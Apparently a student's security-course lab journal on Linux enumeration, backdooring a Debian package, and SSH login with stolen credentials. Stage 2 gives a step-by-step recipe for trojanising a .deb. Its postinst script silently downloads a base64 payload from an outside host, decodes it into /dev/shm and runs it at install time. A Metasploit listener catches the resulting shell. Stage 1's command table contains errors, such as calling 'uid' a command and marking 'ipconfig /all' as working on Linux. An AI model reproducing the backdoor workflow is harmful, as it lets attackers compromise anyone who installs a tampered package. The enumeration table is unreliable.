## STAGE 1: Backdooring an ELF

**Attempting Windows Enum Commands in a Linux Environment.**

**COMMAND --- WORKED ON LINUX? --- NOTES (if any)**

- `whoami /all` --- NO --- Working Alternative: `uid`

- `netstat` --- YES --- NO NOTES

- `sc query` --- NO --- Working Alternative: `systemctl list-units --type=service`

- `ipconfig /all` --- YES --- Working Alternatives: `ip addr` and `ip route`

- `arp -a` --- NO --- Working Alternative: `ip neighbor`

- `systeminfo` --- NO --- Working Alternative: `sysinfo`

## Stage 2: Backdooring a .deb

**Basic Workflow:**
- `curl -O (.deb file address)`
- `dpkg-deb -R (.deb file.deb) (.deb file)`
- `cd (.deb file)/`
- `cd DEBIAN/`
- `ls`
- **( IF THE .DEB FILE DOES NOT HAVE A postinst FILE, MAKE ONE: )**
- `touch postinst`
- `nano postinst`
  - `#!/bin/sh`
  - `curl --silent http://192.168.77.60/y.b 2>/dev/null | base64 -d > /dev/shm/runrun 2>/dev/null && chmod +x /dev/shm/runrun && /dev/shm/runrun >/dev/null 2>&1 \&`
  - `exit 0`
- `chmod 0755 postinst`
- **( GO BACK TO YOUR PARENT / Downloads DIRECTORY )**
- `base64 backdoor > y.b`
- `python3 -m http.server 4000`
- `mv (.deb file.deb) (.deb file.deb.bk)`
- `dpkg-deb -b (.deb file)`
- **( THEN START METASPLOIT LISTENER )** 

- **( ON LINUX )**
- `curl (.deb file.deb)`
- sudo dpkg -i (.deb file.deb)

**[VIDEO FOR SUBMISSION](https://github.com/Cdugz/SEC-335-Tech-Journal/blob/main/backdoor.mp4)**

# Stage 3: Stolen Credentials: ssh_login

Screenshot of Successful Session & Workflow:
- <img width="615" height="523" alt="image" src="https://github.com/user-attachments/assets/67d2cebe-4a86-48d0-9093-afe66ce84d03" />

